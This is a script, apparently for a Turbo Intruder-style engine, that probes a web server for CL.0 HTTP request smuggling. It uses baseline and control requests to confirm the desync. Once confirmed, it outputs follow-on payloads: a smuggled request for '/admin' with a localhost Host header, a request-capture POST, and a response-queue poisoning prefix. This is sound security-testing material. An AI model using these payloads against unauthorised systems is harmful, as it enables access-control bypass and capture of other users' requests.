// CL.0 desync (HTTP Request Smuggler): target.req (no %s, with a Content-Length header) goes out 10 times over one connection with a smuggled request as its body (base_input, default a unique 404 GET with an unfinished header line); confirmed only when 3 answered baselines agree, the later response carries the prefix path's control answer twice, and a no-prefix control stays clean; otherwise open with the reason. Prints one JSON verdict line with next and uses.
fn queue_requests(target, wordlists) {
    if !target.req.contains("Content-Length: ") { throw "smuggle-cl0: target.req needs a Content-Length header"; }
    let engine = request_engine(#{ endpoint: target.endpoint, concurrent_connections: 1, requests_per_connection: 100, pipeline: false, max_retries_per_request: 0 });
    let smuggled = if target.base_input == "" { default_prefix() } else { target.base_input };
    if !smuggled.contains("\r") { smuggled.replace("\n", "\r\n"); }
    let head = target.req.sub_string(0, target.req.index_of("\r\n\r\n") + 4);
    let sent = 0;
    let base = ();
    let base_ok = 0;
    let base_agree = true;
    let odd = "";
    for i in 0..3 {
        let b = engine.send(target.req, (), #{ label: "baseline" });
        sent += 1;
        if !is_answered(b) {
            if odd == "" { odd = "baseline request failed or answered " + b.status + " (" + b.error + ")"; }
        } else if base == () {
            base = b;
            base_ok = 1;
        } else {
            base_ok += 1;
            if !same_answer(base, b) { base_agree = false; }
        }
    }
    if base_ok < 3 || !base_agree {
        let why = if base_ok < 3 { "fewer than 3 answered baselines" } else { "the 3 baselines do not agree (changing page or rate limit)" };
        finish(engine, "open", why + (if odd != "" { "; " + odd } else { "" }), sent, 0, base_ok);
        return;
    }
    let proof = engine.send(proof_request(smuggled), (), #{ label: "proof control" });
    sent += 1;
    if !is_answered(proof) || same_answer(proof, base) {
        finish(engine, "open", "the direct request for the smuggled path did not answer distinctly from the baseline", sent, 0, base_ok);
        return;
    }
    for i in 0..2 {
        let c = engine.send(target.req, (), #{ label: "control" });
        sent += 1;
        if !is_answered(c) || !same_answer(c, base) {
            odd = "the control with the same shape but without the prefix did not stay clean";
        }
    }
    if odd != "" {
        finish(engine, "open", odd, sent, 0, base_ok);
        return;
    }
    let hits = 0;
    let noise = "";
    for i in 0..8 {
        let a = engine.send(head + smuggled, (), #{ label: "attack" });
        sent += 1;
        if !is_answered(a) && noise == "" { noise = "attack request failed or answered " + a.status + " (" + a.error + ")"; }
        if i > 0 {
            let v = engine.send(target.req, (), #{ label: "follow-up" });
            sent += 1;
            if !is_answered(v) {
                if noise == "" { noise = "follow-up request failed or answered " + v.status + " (" + v.error + ")"; }
            } else if same_answer(v, proof) {
                v.label = "smuggled";
                table.add(v);
                hits += 1;
            }
        }
    }
    let verdict = if hits >= 2 {
        "confirmed"
    } else if noise != "" {
        "open"
    } else if hits == 1 {
        "open"
    } else {
        "not_shown"
    };
    let reason = if verdict == "confirmed" {
        "clean follow-ups carried the prefix's control answer " + hits + " times; baselines agree and the no-prefix control is clean"
    } else if noise != "" {
        noise
    } else if hits == 1 {
        "only one clean follow-up carried the prefix proof; it did not repeat twice"
    } else {
        "no clean follow-up matched the prefix's control answer"
    };
    finish(engine, verdict, reason, sent, hits, base_ok);
}
fn handle_response(req, interesting) {}
fn is_answered(r) { r.status != 0 && r.error == () && r.status != 429 && r.status != 503 }
fn same_answer(a, b) {
    a.status == b.status
        && atk_mask(http_body(a.response)) == atk_mask(http_body(b.response))
        && atk_mask(atk_location(a.response)) == atk_mask(atk_location(b.response))
}
fn header_lines(req) {
    let out = [];
    let sep = req.index_of("\r\n\r\n");
    let head = if sep >= 0 { req.sub_string(0, sep) } else { req };
    let lines = head.split("\r\n");
    for i in 0..lines.len() {
        if i > 0 && lines[i].contains(":") { out.push(lines[i]); }
    }
    out
}
fn header_name(line) {
    let i = line.index_of(":");
    if i <= 0 { "" } else { line.sub_string(0, i).trim().to_lower() }
}
fn proof_request(prefix) {
    let pline = prefix.split("\r\n")[0];
    let pparts = pline.split(" ");
    let tline = target.req.split("\r\n")[0];
    let tparts = tline.split(" ");
    let method = if pparts.len() > 0 && pparts[0] != "" { pparts[0] } else if tparts.len() > 0 { tparts[0] } else { "GET" };
    let path = if pparts.len() > 1 { pparts[1] } else if tparts.len() > 1 { tparts[1] } else { "/" };
    let merged = #{};
    for line in header_lines(target.req) {
        let n = header_name(line);
        if n != "" && n != "content-length" && n != "transfer-encoding" { merged[n] = line; }
    }
    for line in header_lines(prefix) {
        let n = header_name(line);
        if n != "" && n != "content-length" { merged[n] = line; }
    }
    let head = method + " " + path + " HTTP/1.1";
    for n in merged.keys() { head += "\r\n" + merged[n]; }
    head + "\r\n\r\n"
}
fn host() {
    let h = if target.endpoint.contains("://") { target.endpoint.split("://")[1] } else { "localhost" };
    let cut = -1;
    for ch in ["/", "?", "#"] {
        let i = h.index_of(ch);
        if i >= 0 && (cut < 0 || i < cut) { cut = i; }
    }
    if cut >= 0 { h = h.sub_string(0, cut); }
    h
}
fn default_prefix() {
    "GET /fjn404" + randstr(8, true) + " HTTP/1.1\r\nX-YzBqv: "
}
fn next_call(example, request, prefix) {
    let o = #{ example: example, request: request, base_input: prefix };
    if target.endpoint != "" { o.endpoint = target.endpoint; }
    o
}
fn finish(engine, verdict, reason, sent, hits, baselines) {
    let h = host();
    let next = next_call("smuggle-cl0", target.req, default_prefix());
    let uses = [];
    if verdict == "confirmed" {
        uses.push(#{ name: "bypass", intruder: next_call("smuggle-cl0", target.req, "GET /admin HTTP/1.1\r\nHost: localhost\r\nX-YzBqv: ") });
        uses.push(#{ name: "reflect", intruder: next_call("smuggle-cl0", target.req, "POST /reflect HTTP/1.1\r\nHost: " + h + "\r\nContent-Length: " + target.req.len() + "\r\n\r\n") });
        uses.push(#{ name: "queue", intruder: next_call("smuggle-cl0", target.req, "GET /fjn404q" + randstr(8, true) + " HTTP/1.1\r\nHost: " + h + "\r\nX-YzBqv: ") });
    }
    print(json_encode(#{
        verdict: verdict, class: "CL.0", reason: reason, sent: sent, hits: hits,
        baselines: baselines, unsent: [],
        next: if verdict == "confirmed" { next } else { () },
        uses: uses
    }));
}
